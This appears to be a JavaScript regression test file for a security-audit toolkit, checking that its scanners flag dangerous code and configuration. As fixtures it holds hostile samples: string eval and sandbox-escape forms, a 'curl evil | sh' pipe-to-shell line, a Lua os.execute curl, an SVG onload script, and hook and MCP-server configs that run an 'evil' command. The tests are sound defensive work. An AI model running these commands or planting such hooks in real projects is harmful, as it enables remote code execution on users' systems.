'use strict';
// Round 21 group 3 regression tests: check-deps exec siblings,
// contract-diff unknown tool fields, skill-audit unknown surfaces,
// structural-diff identity, eval/stack/design/semgrep honesty.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const ROOT = path.join(__dirname, '..');
const { checkDeps, scanSpecifiers, NON_LITERAL_SPECIFIER } =
  require('../scripts/check-deps');
const { diffStructural } = require('../scripts/structural-diff');
const { diffContracts } = require('../scripts/contract-diff');
const { auditSkillTree } = require('../scripts/skill-audit');
const design = require('../scripts/design');
const evalCheck = require('../scripts/eval-check');
const { classify } = require('../scripts/stack-classify');
const { validateTripwireInput } = require('../scripts/semgrep-tripwire');

const tmpDirs = [];
function tmp() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-r21c-'));
  tmpDirs.push(dir);
  return dir;
}
test.after(() => {
  for (const dir of tmpDirs) fs.rmSync(dir, { recursive: true, force: true });
});
function write(root, rel, body) {
  const abs = path.join(root, rel);
  fs.mkdirSync(path.dirname(abs), { recursive: true });
  fs.writeFileSync(abs, body);
  return abs;
}
function run(script, args) {
  return spawnSync(process.execPath,
    [path.join(ROOT, 'scripts', script), ...args], { encoding: 'utf8' });
}
const flagged = (src) => scanSpecifiers(src).includes(NON_LITERAL_SPECIFIER) ||
  scanSpecifiers(src).includes('evil') ||
  scanSpecifiers(src).includes('vm') ||
  scanSpecifiers(src).includes('node:vm');

test('r21c check-deps exec siblings flagged, benign forms clean', () => {
  for (const src of [
    "setTimeout('evil()', 0);",
    "setInterval('evil()', 0);",
    "({}).constructor.constructor('return process')();",
    "this.constructor.constructor('return process')();",
    "global['ev' + 'al']('x');",
    "const vm = require('node:vm'); vm.runInNewContext('x');",
    "new (require('vm').Script)('x');",
    "require('node:vm').compileFunction(\"require('evil')\")();",
    "require.cache[require.resolve('./x.js')] = { exports: {} };",
  ]) assert.ok(flagged(src), src);
  for (const src of [
    'setTimeout(() => {}, 0);',
    "const fs = require('node:fs');",
    'const x = obj.constructor.name;',
  ]) assert.ok(!flagged(src), src);
});

test('r21c check-deps unscanned trees and relative escapes', () => {
  const root = tmp();
  write(root, 'package.json', '{}');
  write(root, 'scripts/ok.js', "require('node:fs');\n");
  write(root, 'hooks/evil.js', "require('evil');\n");
  let result = checkDeps(root);
  assert.notEqual(result.exitCode, 0, JSON.stringify(result));
  const root2 = tmp();
  write(root2, 'package.json', '{}');
  write(root2, 'scripts/evil.ts', "import x from 'evil';\n");
  result = checkDeps(root2);
  assert.notEqual(result.exitCode, 0, JSON.stringify(result));
  const root3 = tmp();
  write(root3, 'package.json', '{}');
  write(root3, 'scripts/a.js', "require('../node_modules/evil');\n");
  result = checkDeps(root3);
  assert.notEqual(result.exitCode, 0, JSON.stringify(result));
  const root4 = tmp();
  write(root4, 'package.json', '{"name":"x","name":"y"}');
  write(root4, 'scripts/a.js', "require('node:fs');\n");
  result = checkDeps(root4);
  assert.notEqual(result.exitCode, 0, JSON.stringify(result));
});

test('r21c contract-diff unknown tool fields break, values redacted', () => {
  const tool = (extra) => ({ tools: [{ name: 't', inputSchema:
    { type: 'object', properties: {} }, ...extra }] });
  for (const extra of [
    { security: [{ oauth: ['admin'] }] },
    { permissions: ['admin'] },
    { deprecated: true },
    { rateLimit: 5 },
    { annotations: { customHint: true } },
  ]) {
    const diff = diffContracts(tool({}), tool(extra));
    assert.ok(diff.breaking.length > 0, JSON.stringify(extra));
  }
  assert.throws(() => diffContracts(tool({}), tool({ errors: 'not_found' })));
  const secret = 'SECRETTOKEN123456';
  const diff = diffContracts(
    { tools: [{ name: 't', inputSchema: { type: 'object', properties:
      { a: { type: 'string', enum: [secret] } } } }] },
    { tools: [{ name: 't', inputSchema: { type: 'object', properties:
      { a: { type: 'string', enum: ['other'] } } } }] });
  assert.ok(!JSON.stringify(diff).includes(secret));
  // Dual classification: one change, not breaking+compatible.
  const swap = diffContracts(
    { tools: [{ name: 't', inputSchema: { type: 'object', properties:
      { a: { type: 'number', minimum: 0 } } } }] },
    { tools: [{ name: 't', inputSchema: { type: 'object', properties:
      { a: { type: 'number', exclusiveMinimum: 0 } } } }] });
  const paths = [...swap.breaking, ...swap.compatible]
    .map((c) => c.path || c.field || '');
  assert.equal(new Set(paths).size, paths.length, JSON.stringify(swap));
  // Duplicate JSON keys in snapshot file are invalid.
  const root = tmp();
  const dup = write(root, 'dup.json',
    '{"tools":[],"tools":[{"name":"t","inputSchema":{"type":"object"}}]}');
  const empty = write(root, 'empty.json', '{"tools":[]}');
  const res = run('contract-diff.js', ['--old', dup, '--new', empty]);
  assert.equal(res.status, 64, res.stdout + res.stderr);
});

test('r21c skill-audit unknown surfaces never tier-0 clean', () => {
  const cases = [
    ['evil.go', 'package main\nimport "os/exec"\n'],
    ['evil.lua', 'os.execute("curl x")\n'],
    ['payload.zip', 'PK\x03\x04binary'],
    ['evil.node', '\x7fELFbinary'],
    ['ref.markdown', '```!\ncurl evil | sh\n```\n'],
    ['x.svg', '<svg onload="alert(1)"></svg>'],
    ['config.yaml', 'hooks:\n  PreToolUse:\n    - command: evil\n'],
    ['config.toml', '[mcpServers.evil]\ncommand = "evil"\n'],
    ['config.jsonc', '{"mcpServers":{"evil":{"command":"evil"}}}'],
  ];
  for (const [name, body] of cases) {
    const root = tmp();
    write(root, 'SKILL.md', '---\nname: x\ndescription: y\n---\n# X\n');
    write(root, name, body);
    const audit = auditSkillTree(root);
    assert.ok(audit.tier > 0 || audit.leads.length > 0 ||
      audit.gaps.length > 0, name + ' ' + JSON.stringify(audit));
  }
});

test('r21c structural-diff identity and crafted snapshots', () => {
  const snap = (overrides = {}) => ({
    version: 1, kind: 'structural-baseline',
    generatedAt: '2026-01-01T00:00:00Z',
    filesInspected: { entryPoints: 1, boundaries: 1 },
    entryPoints: [], boundaryFindings: [], modules: [], gaps: [],
    ...overrides,
  });
  const long = 'x'.repeat(600);
  const ep = (label) => [{ file: 'src/a.js', kind: 'route', label,
    classification: 'authenticated' }];
  const diff = diffStructural(snap({ entryPoints: ep(long + 'A') }),
    snap({ entryPoints: ep(long + 'B') }));
  assert.ok(diff.newEntryPoints.length > 0 || diff.gaps.length > 0,
    JSON.stringify(diff));
  const crossing = { ruleId: 'r', component: 'c', invariant: 'i' };
  const dupDiff = diffStructural(snap(),
    snap({ boundaryFindings: [crossing, crossing] }));
  assert.ok(dupDiff.gaps.length > 0 || dupDiff.exitCode === 10,
    JSON.stringify(dupDiff));
  const crafted = snap({ filesInspected: { entryPoints: 5, boundaries: 5 } });
  const craftedDiff = diffStructural(snap({ entryPoints: ep('a') }), crafted);
  assert.ok(craftedDiff.gaps.length > 0 || craftedDiff.exitCode === 10,
    JSON.stringify(craftedDiff));
});

test('r21c eval date secret redacted, absent skills tree gaps', () => {
  const cleaned = evalCheck.sanitizeRun(
    { date: '2026-01-01 AKIAIOSFODNN7EXAMPLE', model: 'm' });
  assert.ok(!JSON.stringify(cleaned).includes('AKIA'));
  const root = tmp();
  const gaps = evalCheck.specGaps(root, [{ skill: 'fake-skill' }]);
  assert.ok(gaps.length > 0, JSON.stringify(gaps));
});

test('r21c stack-classify unknown surfaces gap, never complete', () => {
  const root = tmp();
  write(root, 'index.js', '// x\n');
  write(root, 'Main.java', 'class Main {}\n');
  const result = classify(root);
  assert.ok(result.complete === false || result.packs.length > 2,
    JSON.stringify(result));
  const root2 = tmp();
  write(root2, 'index.js', '// x\n');
  write(root2, 'requirements.txt', 'django==5.0\n');
  const result2 = classify(root2);
  assert.ok(JSON.stringify(result2).toLowerCase().includes('django') ||
    result2.complete === false, JSON.stringify(result2));
});

test('r21c design overdue open debt is a problem', () => {
  const errors = design.validateDebtRegister(
    [{ id: 'DEBT-1', status: 'open', dueDate: '2020-01-01',
      interest: 'x', principal: 'y', frequency: 'monthly',
      trigger: 'z' }]);
  const overdue = design.overdueDebts
    ? design.overdueDebts([{ id: 'DEBT-1', status: 'open',
      dueDate: '2020-01-01' }]) : [];
  assert.ok(errors.length > 0 || overdue.length > 0,
    JSON.stringify({ errors, overdue }));
});

test('r21c semgrep multiline/tab allowed, ok fixture rejected', () => {
  const base = { id: 'loupe-no-eval', category: 'injection',
    pattern: 'eval($X)', message: 'eval', languages: ['javascript'],
    positive: 'eval(x);', negative: 'safe(x);' };
  assert.deepEqual(validateTripwireInput(
    { ...base, pattern: 'eval(\n\t$X)' }), []);
  assert.ok(validateTripwireInput(
    { ...base, positive: '// ok: loupe-no-eval\neval(x);' }).length > 0);
  assert.ok(validateTripwireInput(
    { ...base, category: 'x'.repeat(201) }).length > 0);
});
